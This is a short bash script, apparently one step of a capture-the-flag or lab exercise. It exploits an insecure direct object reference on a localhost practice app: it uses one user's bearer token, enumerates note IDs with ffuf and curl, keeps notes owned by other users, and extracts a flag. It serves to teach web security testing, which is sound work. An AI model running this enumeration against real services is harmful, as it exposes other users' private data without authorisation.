#!/usr/bin/env bash
# 26 IDOR from a Kali terminal: enumerate note IDs with ffuf (or a curl loop) using alice's token; keep others' notes.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; H='Authorization: Bearer alice-token'
curl -s -H "$H" $T/idor/api/me/notes | jq -c .
seq 1 20 > /tmp/wk/ids.txt
ffuf -s -u "$T/idor/api/notes/FUZZ" -w /tmp/wk/ids.txt -H "$H" -mc 200 | sort -n | tr '\n' ' '; echo "<- readable IDs"
for i in $(ffuf -s -u "$T/idor/api/notes/FUZZ" -w /tmp/wk/ids.txt -H "$H" -mc 200); do
  curl -s -H "$H" $T/idor/api/notes/$i | jq -c 'select(.owner != "alice")'
done | tee /tmp/wk/w26
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w26 | head -1)"
